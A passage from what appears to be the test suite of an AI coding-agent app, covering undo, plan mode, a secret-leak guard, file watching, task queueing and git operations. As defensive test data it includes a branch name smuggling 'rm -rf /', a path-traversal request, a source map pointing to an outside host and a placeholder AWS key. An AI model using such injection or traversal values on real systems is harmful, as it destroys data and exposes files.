    if (fs.existsSync(path.join(PROJ, 'src/constants.js'))) throw new Error('a newly-created file should be REMOVED by undo, not left empty')
    undo.undo() // app.js — existed before → restored byte-for-byte
    const now = fs.readFileSync(path.join(PROJ, 'src/app.js'), 'utf8')
    if (now !== appJsBefore) throw new Error('app.js not restored')
    return 'app.js byte-identical; new constants.js removed by undo'
  })

  // ---------- PLAN-mode run ----------
  events.length = 0
  writeScript(planScript)

  await step('plan mode refuses writes and stages nothing', async () => {
    const before = fs.readFileSync(path.join(PROJ, 'src/app.js'), 'utf8')
    const res = await agent.startAgent(
      { projectPath: PROJ, instruction: 'Plan a greeting change', mode: 'plan', provider: 'mock' },
      emit
    )
    if (!res.ok) throw new Error(res.error)
    if (byType('done').length !== 1) throw new Error('plan run did not finish')
    const writeChip = byType('tool').find((e) => e.tool === 'write')
    if (!writeChip || writeChip.ok) throw new Error('plan-mode write was not refused')
    if (agent.getAgentState().staged.length !== 0) throw new Error('plan mode staged an edit')
    if (fs.readFileSync(path.join(PROJ, 'src/app.js'), 'utf8') !== before) throw new Error('plan mode touched disk')
    return 'write refused, nothing staged, disk untouched'
  })

  await step('Secret Leak Guard is the one write that still stays staged, and reject clears it', async () => {
    // Auto-apply's one carve-out (Secret Handling Protocol): a likely hardcoded key/password is left
    // staged instead of written to disk unseen. That is now the ONLY real reason "reject" still exists.
    writeScript([
      'ACTION write src/leaky-write.js\n```js\nconst AWS = "AKIA1234567890ABCDEF"\nmodule.exports = { AWS }\n```',
      'ACTION done\nwrote it'
    ])
    events.length = 0
    await agent.startAgent({ projectPath: PROJ, instruction: 'add aws const', mode: 'build', provider: 'mock' }, emit)
    if (fs.existsSync(path.join(PROJ, 'src/leaky-write.js'))) throw new Error('a likely secret must NOT be auto-applied to disk')
    if (byType('applied').some((e) => e.edit.path === 'src/leaky-write.js')) throw new Error('secret-flagged write must not emit "applied"')
    if (agent.getAgentState().staged.length !== 1) throw new Error('expected 1 staged (the secret-flagged edit)')
    agent.rejectStaged('all')
    if (agent.getAgentState().staged.length !== 0) throw new Error('reject did not clear')
    if (fs.existsSync(path.join(PROJ, 'src/leaky-write.js'))) throw new Error('rejected edit must not exist on disk')
    return 'ok — secret held back from auto-apply, then rejected cleanly'
  })

  await step('conversation memory: a follow-up continues the same transcript', async () => {
    agent.resetSession()
    writeScript(['ACTION done\nFirst run done.'])
    await agent.startAgent({ projectPath: PROJ, instruction: 'first goal', mode: 'build', provider: 'mock' }, emit)
    const after1 = agent.sessionLength()
    if (after1 < 2) throw new Error(`transcript too short after run 1: ${after1}`)
    writeScript(['ACTION done\nFollow-up done.'])
    await agent.startAgent({ projectPath: PROJ, instruction: 'follow-up goal', mode: 'build', provider: 'mock' }, emit)
    const after2 = agent.sessionLength()
    if (after2 <= after1) throw new Error(`transcript did not grow: ${after1} → ${after2}`)
    return `transcript ${after1} → ${after2} messages across runs`
  })

  await step('newChat resets the conversation', async () => {
    const before = agent.sessionLength()
    writeScript(['ACTION done\nFresh chat.'])
    await agent.startAgent(
      { projectPath: PROJ, instruction: 'fresh goal', mode: 'build', provider: 'mock', newChat: true },
      emit
    )
    const after = agent.sessionLength()
    if (after >= before) throw new Error(`newChat did not reset: ${before} → ${after}`)
    return `${before} → ${after} messages after newChat`
  })

  await step('verify-after-apply catches a broken JS file', async () => {
    writeScript([
      'ACTION write src/broken.js\n```js\nfunction oops( {\n  return 1\n}\n```',
      'ACTION done\nWrote it.'
    ])
    events.length = 0
    await agent.startAgent({ projectPath: PROJ, instruction: 'break it', mode: 'build', provider: 'mock' }, emit)
    const applied = byType('applied').find((e) => e.edit.path === 'src/broken.js')
    if (!applied) throw new Error('broken.js was not auto-applied')
    if (!applied.verify) throw new Error('no verify result for broken.js')
    if (applied.verify.ok) throw new Error('syntax error was NOT caught')
    undo.undo() // clean up
    return `caught: ${applied.verify.error}`
  })

  await step('verify-after-apply passes a valid JS file', async () => {
    writeScript([
      'ACTION write src/fine.js\n```js\nmodule.exports = 1\n```',
      'ACTION done\nWrote it.'
    ])
    events.length = 0
    await agent.startAgent({ projectPath: PROJ, instruction: 'fine file', mode: 'build', provider: 'mock' }, emit)
    const applied = byType('applied').find((e) => e.edit.path === 'src/fine.js')
    if (!applied || !applied.verify || !applied.verify.ok) throw new Error(JSON.stringify(applied))
    undo.undo()
    return 'clean file verified ok'
  })

  const indexService = require(path.join(WORKDIR, 'main', 'index-service.js'))
  const staticServer = require(path.join(WORKDIR, 'main', 'static-server.js'))

  await step('symbol index lists exports across files', () => {
    const idx = indexService.buildSymbolIndex(PROJ)
    if (!idx.includes('src/app.js: greet')) throw new Error(`index: ${idx}`)
    if (!idx.includes('MAGIC_TOKEN_XYZ')) throw new Error(`missing util symbol: ${idx}`)
    return idx.replace(/\n/g, ' · ')
  })

  await step('symbols tool locates a definition with file:line', () => {
    const hit = indexService.findSymbol(PROJ, 'greet')
    if (!/^src\/app\.js:1 greet/m.test(hit)) throw new Error(hit)
    return hit.split('\n')[0]
  })

  await step('agent seed includes the symbol index; ACTION symbols works', async () => {
    writeScript(['ACTION symbols greet', 'ACTION done\nFound it.'])
    events.length = 0
    await agent.startAgent(
      { projectPath: PROJ, instruction: 'where is greet?', mode: 'plan', provider: 'mock', newChat: true },
      emit
    )
    const chip = byType('tool').find((e) => e.tool === 'symbols')
    if (!chip || !chip.ok) throw new Error(`symbols chip: ${JSON.stringify(chip)}`)
    return `symbols tool ran (${chip.detail})`
  })

  await step('static server serves HTML with live-reload injected + blocks traversal', async () => {
    const site = path.join(WORKDIR, 'site')
    fs.mkdirSync(site, { recursive: true })
    fs.writeFileSync(path.join(site, 'index.html'), '<html><body><h1>Static OK</h1></body></html>')
    fs.writeFileSync(path.join(site, 'style.css'), 'h1{color:red}')
    const handle = await staticServer.startStaticServer(site, () => {})
    try {
      const page = await fetch(handle.url).then((r) => r.text())
      if (!page.includes('Static OK')) throw new Error('index.html not served')
      if (!page.includes('__studio_reload')) throw new Error('live-reload script not injected')
      const css = await fetch(handle.url + 'style.css')
      if (!css.headers.get('content-type')?.includes('text/css')) throw new Error('wrong css MIME')
      const evil = await fetch(handle.url + '..%2f..%2fscript.json')
      if (evil.status === 200) throw new Error('path traversal served a file outside the root')
      return `served at ${handle.url}, traversal → ${evil.status}`
    } finally {
      handle.close()
    }
  })

  await step('React 19 traces resolve to the project line: Next.js endpoint, source maps, libraries skipped', async () => {
    const r19 = (() => {
      execSync(`"${esbuild}" "${path.join(SRC, 'preload', 'react19-source.ts')}" --outdir="${path.join(WORKDIR, 'preload')}" --format=cjs --platform=node --log-level=silent`, { cwd: REPO })
      return require(path.join(WORKDIR, 'preload', 'react19-source.js'))
    })()
    const root = '/work/my app'
    const O = 'http://localhost:3000'
    const stack = (...at) => ['Error: react-stack-top-frame', '    at exports.jsxDEV (http://localhost:3000/lib.js:1:1)', ...at.map((a) => '    at ' + a), '    at Object.react_stack_bottom_frame (http://localhost:3000/lib.js:9:9)', '    at after (http://localhost:3000/a.js:1:1)'].join('\n')
    // Two lines of compiled code: 2:1 comes from line 3, 2:11 from line 5.
    const map = { version: 3, sources: ['file:///work/my%20app/components/Card.tsx'], mappings: ';AAEA,UAEA' }
    const lib = { version: 3, sources: ['file:///work/my%20app/node_modules/x/y.js'], mappings: 'AAAA' }
    const asked = []
    const get = async (url, init) => {
      asked.push(url)
      if (url.endsWith('/a.js')) return new Response('x\n//# sourceMappingURL=a.js.map')
      if (url.endsWith('/a.js.map')) return new Response(JSON.stringify({ version: 3, sections: [{ offset: { line: 0, column: 0 }, map: lib }, { offset: { line: 4, column: 0 }, map }] }))
      if (url.endsWith('/evil.js')) return new Response('//# sourceMappingURL=http://elsewhere.test/m')
      if (url.endsWith('stack-frames')) {
        const f = JSON.parse(init.body).frames[0]
        const file = f.file.includes('page') ? 'app/page.tsx' : '../../packages/ui/Button.tsx'
        return Response.json([{ status: 'fulfilled', value: { originalStackFrame: f.line1 > 50 ? { file, lineNumber: 8 } : { file, line1: 7 } } }])
      }
      throw new Error('unexpected ' + url)
    }
    const at = async (...t) => { const s = await r19.resolveTraces(t, root, O, get); return s ? `${s.name}@${s.file}:${s.line}` : 'none' }
    const eq = (got, want) => { if (got !== want) throw new Error(`${got}, expected ${want}`) }
    eq(await at({ name: 'svg', stack: stack(`Card (${O}/a.js:6:14)`) }), 'svg@components/Card.tsx:5')
    eq(await at({ name: 'h1', stack: stack('Page (about://React/Server/file:///x/page.js?3:23:264)') }), 'h1@app/page.tsx:7')
    eq(await at({ name: 'h1', stack: stack('Page (about://React/Server/file:///x/page.js?3:99:2)') }), 'h1@app/page.tsx:8') // Next.js 15 field names
    // A library's own markup, and a shared package outside the project, lead to where the project uses them.
    eq(await at({ name: 'a', stack: stack(`Link (${O}/a.js:1:1)`) }, { name: 'b', stack: stack('Button (about://React/Server/file:///x/ui.js?1:2:3)') }, { name: 'Link', stack: stack(`Card (${O}/a.js:6:1)`) }), 'Link@components/Card.tsx:3')
    eq(await at({ name: 'x', stack: stack() }), 'none')
    eq(await at({ name: 'x', stack: stack(`E (${O}/evil.js:1:1)`, 'F (http://elsewhere.test/b.js:1:1)') }), 'none')
    if (asked.some((u) => !u.startsWith(O))) throw new Error('asked a server that is not the preview')
    return 'server and browser components, both Next.js field names, libraries skipped, no outside requests'
  })

  await step('plain websites are click-to-edit: every element knows its file and line, and nothing else changes', async () => {
    const page = [
      '<!DOCTYPE html>', '<html><head><title>a < b</title>', '<style>p > b { color: red }</style></head>', '<body class="x">',
      '<!-- <p>not me</p> -->', '<h1', '  title="a > b">Hi</h1>', '<img src=a.png/><br/>',
      '<script>const t = "<p>no</p>"; if (1<2) {}</script>', '<svg><path d="M0 0" /></svg>', '</body></html>'
    ].join('\n')
    const out = staticServer.stampHtml(page, 'sub/a"b.html')
    if (out.replace(/ data-canvas-(?:file|line|name|fallback)="[^"]*"/g, '') !== page) throw new Error('stamping changed more than its own marks')
    const got = [...out.matchAll(/data-canvas-line="(\d+)" data-canvas-name="(\w+)"/g)].map((m) => `${m[2]}:${m[1]}`).join(' ')
    if (got !== 'h1:6 img:8 br:8 svg:10 path:10') throw new Error(`stamped: ${got}`)
    if (!out.includes('data-canvas-file="sub/a&quot;b.html"')) throw new Error('the file name must be escaped')
    return got
  })

  await step('writeFile creates missing parent folders (a fresh project has no src/ yet)', async () => {
    // Real bug report: the agent scaffolds a brand-new project and proposes `src/Calculator.java`
    // before `src/` exists. writeFile used to call writeFileSync directly with no mkdir, so Apply
    // failed with ENOENT on the very first file of a new nested folder — the agent's own "build me
    // a small project" flow was broken for exactly the case it exists to handle.
    const fsvc = require(path.join(WORKDIR, 'main', 'fs-service.js'))
    const root = fs.mkdtempSync(path.join(require('node:os').tmpdir(), 'atomic-newproj-'))
    try {
      const res = fsvc.writeFile(root, 'src/Calculator.java', 'public class Calculator {}\n')
      if (!res.ok) throw new Error('writeFile into a non-existent folder must create it, not fail: ' + JSON.stringify(res))
      const abs = path.join(root, 'src', 'Calculator.java')
      if (!fs.existsSync(abs)) throw new Error('file was not actually written')
      if (fs.readFileSync(abs, 'utf8') !== 'public class Calculator {}\n') throw new Error('wrong content written')
      // Two levels deep, to prove it is not a one-level special case.
      const res2 = fsvc.writeFile(root, 'src/main/deep/Nested.java', 'class Nested {}\n')
      if (!res2.ok || !fs.existsSync(path.join(root, 'src/main/deep/Nested.java'))) throw new Error('multi-level missing folders must all be created: ' + JSON.stringify(res2))
    } finally {
      fs.rmSync(root, { recursive: true, force: true })
    }
    return 'src/Calculator.java in a folder that does not exist yet → folder created, file written, content correct; multi-level nesting too'
  })

  await step('parseAnsi: real ANSI-colored command output renders as styled segments, not garbage text', async () => {
    // "The terminal must look like a real terminal" — colored git/npm/test output previously showed as
    // raw \x1b[32m escape-code garbage (FORCE_COLOR was always 0). Now the interactive terminal opts
    // into color and this parser turns the codes into styled spans instead of visible junk.
    const { parseAnsi } = require(path.join(WORKDIR, 'shared', 'ansi.js'))
    const green = parseAnsi('\x1b[32m✓ 12 passed\x1b[0m')
    if (green.length !== 1 || green[0].text !== '✓ 12 passed' || green[0].fg !== '#98c379') throw new Error('green SGR must color the text: ' + JSON.stringify(green))
    const boldRed = parseAnsi('\x1b[1;31mERROR\x1b[0m: broken')
    if (boldRed.length !== 2 || boldRed[0].text !== 'ERROR' || !boldRed[0].bold || boldRed[0].fg !== '#e06c75') throw new Error('bold+red combined SGR wrong: ' + JSON.stringify(boldRed))
    if (boldRed[1].text !== ': broken' || boldRed[1].fg) throw new Error('style must reset after \\x1b[0m: ' + JSON.stringify(boldRed))
    // Cursor-movement / clear-line / OSC-title sequences must vanish silently, never show as literal junk.
    const spinner = parseAnsi('\x1b[2K\x1b[1Gspinner frame')
    if (spinner.map((s) => s.text).join('') !== 'spinner frame') throw new Error('non-color escapes must be stripped, not shown: ' + JSON.stringify(spinner))
    const title = parseAnsi('\x1b]0;window title\x07visible text')
    if (title.map((s) => s.text).join('') !== 'visible text') throw new Error('OSC (window-title) sequences must be stripped: ' + JSON.stringify(title))
    // Plain text with no codes at all must pass through byte-identical.
    const plain = parseAnsi('nothing fancy here')
    if (plain.length !== 1 || plain[0].text !== 'nothing fancy here' || plain[0].fg) throw new Error('plain text must be untouched: ' + JSON.stringify(plain))
    return 'green/bold-red SGR colored correctly, reset clears style, cursor-movement + OSC-title escapes stripped silently, plain text untouched'
  })

  await step('watchProject detects changes made OUTSIDE the app (Finder/terminal/npm install), debounced', async () => {
    // Real bug report: the file tree only ever reflected the app's OWN writes. Anything that changed the
    // project another way — a terminal command, npm install, Finder, git checkout — looked like nothing
    // happened until some unrelated app action happened to bump the tree.
    const { watchProject } = require(path.join(WORKDIR, 'main', 'watcher.js'))
    const root = fs.mkdtempSync(path.join(require('node:os').tmpdir(), 'atomic-watch-'))
    const seen = []
    const stop = watchProject(root, (paths) => seen.push(paths))
    try {
      await sleep(200) // let the watcher actually attach before the first write
      fs.writeFileSync(path.join(root, 'external.txt'), 'hi')
      await sleep(700) // past the 350ms debounce
      if (!seen.length) throw new Error('an external file creation must be detected')
      const flat = seen.flat()
      if (!flat.includes('external.txt')) throw new Error('the changed path must be reported: ' + JSON.stringify(seen))

      // A whole node_modules install (real npm-install shape: many files, nested, rapid) must collapse
      // into total silence — noise-filtered, not merely coalesced into one big noisy batch.
      seen.length = 0
      fs.mkdirSync(path.join(root, 'node_modules', 'pkg'), { recursive: true })
      for (let i = 0; i < 40; i++) fs.writeFileSync(path.join(root, 'node_modules', 'pkg', `f${i}.js`), 'x')
      await sleep(700)
      if (seen.flat().some((p) => p.includes('node_modules'))) throw new Error('node_modules churn must never reach the renderer: ' + JSON.stringify(seen))

      // A real source file changed DURING that same noisy window must still get through — the filter
      // must reject node_modules specifically, not go silent on everything while it's busy.
      seen.length = 0
      fs.mkdirSync(path.join(root, 'src'), { recursive: true })
      fs.writeFileSync(path.join(root, 'src', 'App.tsx'), 'export {}')
      await sleep(700)
      if (!seen.flat().some((p) => p === 'src/App.tsx' || p.endsWith('/App.tsx'))) throw new Error('a real source file must still be reported: ' + JSON.stringify(seen))

      // A rapid burst of edits to ONE file must debounce into a single batch, not one event per write.
      seen.length = 0
      for (let i = 0; i < 10; i++) fs.writeFileSync(path.join(root, 'src', 'burst.txt'), String(i))
      await sleep(700)
      if (seen.length !== 1) throw new Error('a rapid burst on one file must debounce into ONE batch, not ' + seen.length)
    } finally {
      stop()
      fs.rmSync(root, { recursive: true, force: true })
    }
    return 'external create detected; node_modules churn silently filtered; a real file changed in the same window still reported; a rapid burst debounces to one batch'
  })

  await step('undo timeline: history() lists entries, undoTo() rewinds LIFO to a point', async () => {
    const fsvc = require(path.join(WORKDIR, 'main', 'fs-service.js'))
    const before = undo.history().length
    const f1 = fs.readFileSync(path.join(PROJ, 'src/app.js'), 'utf8')
    const f2 = fs.readFileSync(path.join(PROJ, 'src/util.js'), 'utf8')
    fsvc.writeFile(PROJ, 'src/app.js', f1 + '// t1\n')
    fsvc.writeFile(PROJ, 'src/util.js', f2 + '// t2\n')
    fsvc.writeFile(PROJ, 'src/app.js', f1 + '// t1\n// t3\n')
    const h = undo.history()
    if (h.length !== before + 3) throw new Error(`history: ${before} → ${h.length}`)
    if (!h[h.length - 1].ts || !h[h.length - 1].label) throw new Error('entry missing ts/label')
    const restored = undo.undoTo(before) // rewind all three at once
    if (restored.length !== 3) throw new Error(`restored ${restored.length}`)
    if (fs.readFileSync(path.join(PROJ, 'src/app.js'), 'utf8') !== f1) throw new Error('app.js not rewound')
    if (fs.readFileSync(path.join(PROJ, 'src/util.js'), 'utf8') !== f2) throw new Error('util.js not rewound')
    if (undo.history().length !== before) throw new Error('history not trimmed')
    return `3 changes → one revert-to-point → both files byte-identical`
  })

  await step('undoDiff(index): per-change diff = what that one edit did', async () => {
    const fsvc = require(path.join(WORKDIR, 'main', 'fs-service.js'))
    const base = undo.history().length // next snapshot lands here
    const orig = fs.readFileSync(path.join(PROJ, 'src/app.js'), 'utf8')
    fsvc.writeFile(PROJ, 'src/app.js', orig + '// MARK_A\n') // snapshot @ base, previous = orig
    fsvc.writeFile(PROJ, 'src/app.js', orig + '// MARK_A\n// MARK_B\n') // snapshot @ base+1
    // First edit: before=orig, after=next-snapshot.previous (=orig+MARK_A) → shows MARK_A added.
    const dA = undo.undoDiff(base)
    if (!dA.some((l) => l.kind === 'add' && l.text.includes('MARK_A'))) throw new Error('diff A missing added MARK_A: ' + JSON.stringify(dA))
    if (dA.some((l) => l.text.includes('MARK_B'))) throw new Error('diff A leaked the later edit')
    // Second edit: before=orig+MARK_A, after=current file → shows MARK_B added (MARK_A now context/folded).
    const dB = undo.undoDiff(base + 1)
    if (!dB.some((l) => l.kind === 'add' && l.text.includes('MARK_B'))) throw new Error('diff B missing added MARK_B: ' + JSON.stringify(dB))
    if (dB.some((l) => l.kind === 'add' && l.text.includes('MARK_A'))) throw new Error('diff B wrongly re-added MARK_A')
    if (undo.undoDiff(9999).length !== 0) throw new Error('out-of-range index should be []')
    // Reused-index freshness (the invariant the Replay diff-cache fix relies on): pop the top
    // snapshot, then edit a DIFFERENT file so it snapshots at the SAME integer index. undoDiff
    // for that index must reflect the NEW file's change, never the popped one's stale diff.
    undo.undoTo(base + 1) // pop the MARK_B snapshot (index base+1); app.js keeps MARK_A
    const utilOrig = fs.readFileSync(path.join(PROJ, 'src/util.js'), 'utf8')
    fsvc.writeFile(PROJ, 'src/util.js', utilOrig + '// REUSED_IDX\n') // snapshots at reused index base+1
    const dReuse = undo.undoDiff(base + 1)
    if (!dReuse.some((l) => l.kind === 'add' && l.text.includes('REUSED_IDX'))) throw new Error('reused index did not reflect the NEW change: ' + JSON.stringify(dReuse))
    if (dReuse.some((l) => l.text.includes('MARK_B'))) throw new Error('reused index served the popped change’s stale diff')
    undo.undoTo(base) // clean up: rewind + trim stack so the fixtures stay byte-identical
    if (fs.readFileSync(path.join(PROJ, 'src/app.js'), 'utf8') !== orig) throw new Error('app.js not restored')
    if (fs.readFileSync(path.join(PROJ, 'src/util.js'), 'utf8') !== utilOrig) throw new Error('util.js not restored')
    return `per-change diff isolates each edit; reused index stays fresh; out-of-range → []`
  })

  await step('a second start while running is QUEUED (background agents), not refused', async () => {
    writeScript(['ACTION run node src/app.js', 'ACTION done\nok'])
    events.length = 0
    const p = agent.startAgent({ projectPath: PROJ, instruction: 'x', mode: 'build', provider: 'mock' }, emit)
    const second = await agent.startAgent({ projectPath: PROJ, instruction: 'y', mode: 'build', provider: 'mock' }, emit)
    if (!second.ok || !second.queued) throw new Error(JSON.stringify(second))
    await p
    await new Promise((r) => setTimeout(r, 600)) // queued run drains with the same script
    if (agent.getAgentState().running || agent.getAgentState().queued) throw new Error('queue did not drain')
    return 'second start queued, drained cleanly'
  })

  await step('Multi-Agent Board: finished ring records status+turns; queue exposes instructions', async () => {
    // A completed run lands in the finished ring as 'done' with a turn count.
    writeScript(['ACTION read_file src/app.js', 'ACTION done\nlooked at it'])
    events.length = 0
    await agent.startAgent({ projectPath: PROJ, instruction: 'inspect the app', mode: 'build', provider: 'mock', newChat: true }, emit)
    let st = agent.getAgentState()
    if (st.active) throw new Error('active should be null when idle')
    const last = (st.finished || [])[0]
    if (!last || last.status !== 'done' || last.instruction !== 'inspect the app') throw new Error('finished run not recorded: ' + JSON.stringify((st.finished || []).slice(0, 2)))
    if (last.turns < 1 || typeof last.startedAt !== 'number' || typeof last.endedAt !== 'number') throw new Error('turns/timestamps missing')
    // While one runs, a second is queued and exposed as a task with its instruction.
    writeScript(['ACTION run node src/app.js', 'ACTION done\nok'])
    events.length = 0
    const p = agent.startAgent({ projectPath: PROJ, instruction: 'first background task', mode: 'build', provider: 'mock', newChat: true }, emit)
    const second = await agent.startAgent({ projectPath: PROJ, instruction: 'second background task', mode: 'build', provider: 'mock' }, () => {})
    if (!second.queued) throw new Error('second start was not queued')
    st = agent.getAgentState()
    if (!st.active || st.active.status !== 'running') throw new Error('no running active task while busy')
    if (!(st.queuedTasks || []).some((t) => t.instruction === 'second background task' && t.status === 'queued')) throw new Error('queued task instruction not exposed: ' + JSON.stringify(st.queuedTasks))
    await p
    await new Promise((r) => setTimeout(r, 700))
    if (agent.getAgentState().running) throw new Error('queue did not drain')
    return `finished[done · ${last.turns} turns]; queuedTasks carried the instruction`
  })

  await step('Queue is confined to ONE project (shared staged-Map safety)', async () => {
    writeScript(['ACTION run node src/app.js', 'ACTION done\nok'])
    const p = agent.startAgent({ projectPath: PROJ, instruction: 'A task', mode: 'build', provider: 'mock', newChat: true }, emit)
    // Same project → queues.
    const same = await agent.startAgent({ projectPath: PROJ, instruction: 'A follow-up', mode: 'build', provider: 'mock' }, () => {})
    if (!same.queued) throw new Error('same-project follow-up should queue')
    // Different project while busy → REFUSED (would corrupt the global staged Map on apply).
    const other = await agent.startAgent({ projectPath: PROJ + '-other', instruction: 'B task', mode: 'build', provider: 'mock' }, () => {})
    if (other.ok || !/another project/i.test(other.error || '')) throw new Error('cross-project queue not refused: ' + JSON.stringify(other))
    await p
    await new Promise((r) => setTimeout(r, 800))
    if (agent.getAgentState().running) throw new Error('queue did not drain')
    return 'same-project queues; cross-project refused'
  })

  await step('Cancel clears the pending queue (queued runs stop too)', async () => {
    writeScript(['ACTION run node src/app.js', 'ACTION done\nok'])
    const p = agent.startAgent({ projectPath: PROJ, instruction: 'C1 running', mode: 'build', provider: 'mock', newChat: true }, emit)
    const q = await agent.startAgent({ projectPath: PROJ, instruction: 'C2 queued', mode: 'build', provider: 'mock' }, () => {})
    if (!q.queued) throw new Error('C2 should queue')
    if (!agent.getAgentState().queuedTasks.some((t) => t.instruction === 'C2 queued')) throw new Error('C2 not in the queue')
    agent.cancelAgent()
    if (agent.getAgentState().queued !== 0) throw new Error('cancel did not clear the queue')
    await p
    await new Promise((r) => setTimeout(r, 800))
    if (agent.getAgentState().running || agent.getAgentState().queued) throw new Error('did not settle after cancel')
    return 'cancel cleared the pending queue'
  })

  // ---------- Enterprise: git (real git, local bare origin — zero network) ----------
  const ghMod = require(path.join(WORKDIR, 'main', 'git.js'))
  const conflicts = require(path.join(WORKDIR, 'shared', 'conflicts.js'))
  const REPO_DIR = path.join(WORKDIR, 'gitrepo')
  const ORIGIN = path.join(WORKDIR, 'origin.git')

  await step('git: info/commit/push against a local bare origin', async () => {
    const { execSync: x } = require('node:child_process')
    fs.mkdirSync(REPO_DIR, { recursive: true })
    x(`git init -q -b main "${REPO_DIR}" && git init -q --bare "${ORIGIN}"`, { shell: '/bin/bash' })
    x(`git -C "${REPO_DIR}" config user.email t@t && git -C "${REPO_DIR}" config user.name T`, { shell: '/bin/bash' })
    fs.writeFileSync(path.join(REPO_DIR, 'readme.md'), 'hello\n')
    x(`git -C "${REPO_DIR}" add -A && git -C "${REPO_DIR}" commit -qm init && git -C "${REPO_DIR}" remote add origin "${ORIGIN}" && git -C "${REPO_DIR}" push -qu origin main`, { shell: '/bin/bash' })

    fs.writeFileSync(path.join(REPO_DIR, 'feature.js'), 'module.exports = 1\n')
    const info = await ghMod.gitInfo(REPO_DIR)
    if (!info.isRepo || info.branch !== 'main') throw new Error(JSON.stringify({ isRepo: info.isRepo, branch: info.branch }))
    if (!info.changes.some((c) => c.file === 'feature.js')) throw new Error(`changes: ${JSON.stringify(info.changes)}`)

    // gitCommit no longer stages implicitly (2026-08-31): an unstaged tree has nothing to commit.
    const nothing = await ghMod.gitCommit(REPO_DIR, 'add feature')
    if (nothing.ok) throw new Error('committed with an empty index — implicit `add -A` is back')
    const staged = await ghMod.gitStage(REPO_DIR, ['feature.js'])
    if (!staged.ok || staged.staged !== 1) throw new Error(JSON.stringify(staged))
    const commit = await ghMod.gitCommit(REPO_DIR, 'add feature')
    if (!commit.ok) throw new Error(commit.error)
    const push = await ghMod.gitPush(REPO_DIR)
    if (!push.ok) throw new Error(push.error)
    const originLog = x(`git -C "${ORIGIN}" log --oneline -n 1`, { shell: '/bin/bash' }).toString()
    if (!originLog.includes('add feature')) throw new Error(`origin log: ${originLog}`)
    return `pushed for real → origin HEAD = "${originLog.trim()}"`
  })

  await step('git: branch create + switch + empty-message guard', async () => {
    const bad = await ghMod.gitCommit(REPO_DIR, '   ')
    if (bad.ok) throw new Error('empty commit message accepted')
    const mk = await ghMod.gitCheckout(REPO_DIR, 'feature/x', true)
    if (!mk.ok) throw new Error(mk.error)
    let info = await ghMod.gitInfo(REPO_DIR)
    if (info.branch !== 'feature/x') throw new Error(`branch = ${info.branch}`)
    const back = await ghMod.gitCheckout(REPO_DIR, 'main', false)
    if (!back.ok) throw new Error(back.error)
    const evil = await ghMod.gitCheckout(REPO_DIR, 'x; rm -rf /', false)
    if (evil.ok) throw new Error('shell-metacharacter branch name accepted')
    return 'created feature/x, switched back, injection refused'
  })

  await step('git: stage / unstage round-trip keeps the two lists honest', async () => {
    const { execSync: x } = require('node:child_process')
    fs.writeFileSync(path.join(REPO_DIR, 'a.js'), 'let a = 1\n')
    fs.writeFileSync(path.join(REPO_DIR, 'b.js'), 'let b = 1\n')
    const st = await ghMod.gitStage(REPO_DIR, ['a.js'])
    if (!st.ok) throw new Error(st.error)

    // The porcelain columns must survive: a.js staged (X set), b.js not (untracked).
    const info = await ghMod.gitInfo(REPO_DIR)
    const a = info.changes.find((c) => c.file === 'a.js')
    const b = info.changes.find((c) => c.file === 'b.js')
    if (!a || a.x !== 'A') throw new Error(`a.js X column = ${JSON.stringify(a)}`)
    if (!b || b.x !== '?') throw new Error(`b.js X column = ${JSON.stringify(b)}`)

    const stat = await ghMod.gitStagedStat(REPO_DIR)
    if (!stat.files.some((f) => f.file === 'a.js')) throw new Error(`staged stat: ${JSON.stringify(stat.files)}`)
    if (stat.files.some((f) => f.file === 'b.js')) throw new Error('unstaged file leaked into the staged list')

    const un = await ghMod.gitUnstage(REPO_DIR, ['a.js'])
    if (!un.ok) throw new Error(un.error)
    const after = await ghMod.gitStagedStat(REPO_DIR)
    if (after.files.length !== 0) throw new Error(`still staged: ${JSON.stringify(after.files)}`)
    x(`git -C "${REPO_DIR}" clean -qfd`, { shell: '/bin/bash' })
    return 'staged a.js, saw it in the index only, unstaged it again'
  })

  await step('git: merge conflict surfaces as DATA, resolves, and completes', async () => {
    const { execSync: x } = require('node:child_process')
    const q = { shell: '/bin/bash' }
    x(`git -C "${REPO_DIR}" checkout -q main`, q)
    fs.writeFileSync(path.join(REPO_DIR, 'conf.txt'), 'base\n')
    x(`git -C "${REPO_DIR}" add -A && git -C "${REPO_DIR}" commit -qm base`, q)
    x(`git -C "${REPO_DIR}" checkout -q -b theirs`, q)
    fs.writeFileSync(path.join(REPO_DIR, 'conf.txt'), 'theirs\n')
    x(`git -C "${REPO_DIR}" commit -qam theirs`, q)
    x(`git -C "${REPO_DIR}" checkout -q main`, q)
    fs.writeFileSync(path.join(REPO_DIR, 'conf.txt'), 'ours\n')
    x(`git -C "${REPO_DIR}" commit -qam ours`, q)

    const merged = await ghMod.gitMerge(REPO_DIR, 'theirs')
    if (merged.ok) throw new Error('expected a conflict')
    if (merged.error) throw new Error(`conflict reported as an error: ${merged.error}`)
    if (!merged.conflicts.includes('conf.txt')) throw new Error(JSON.stringify(merged.conflicts))
    if (!(await ghMod.gitMergeInProgress(REPO_DIR))) throw new Error('MERGE_HEAD missing')

    // Completing mid-conflict must be refused, and so must a hand-"resolved" file that
    // still carries markers - precisely the case git itself would let through.
    const early = await ghMod.gitMergeContinue(REPO_DIR)
    if (early.ok) throw new Error('merge completed with a file still unresolved')

    const raw = fs.readFileSync(path.join(REPO_DIR, 'conf.txt'), 'utf8')
    const hunks = conflicts.parseConflicts(raw)
    if (hunks.length !== 1) throw new Error(`parsed ${hunks.length} hunks from real git output`)

    await ghMod.gitResolveFile(REPO_DIR, 'conf.txt') // staged, markers still in it
    const marked = await ghMod.gitCommit(REPO_DIR, 'sneak markers in')
    if (marked.ok) throw new Error('committed a file containing conflict markers')

    fs.writeFileSync(path.join(REPO_DIR, 'conf.txt'), conflicts.resolveHunk(raw, hunks[0], 'incoming'))
    const res = await ghMod.gitResolveFile(REPO_DIR, 'conf.txt')
    if (!res.ok) throw new Error(res.error)
    if ((await ghMod.gitConflicts(REPO_DIR)).length !== 0) throw new Error('still unmerged')
    const done = await ghMod.gitMergeContinue(REPO_DIR)
    if (!done.ok) throw new Error(done.error)
    if (fs.readFileSync(path.join(REPO_DIR, 'conf.txt'), 'utf8').trim() !== 'theirs') throw new Error('wrong side kept')
    return 'conflict to data, markers refused at commit, resolved, merged'
  })

  await step('git: branches report ahead/behind, and hostile URLs are refused', async () => {
    const branches = await ghMod.gitBranches(REPO_DIR)
    const cur = branches.find((b) => b.current)
    if (!cur || cur.name !== 'main') throw new Error(JSON.stringify(branches))
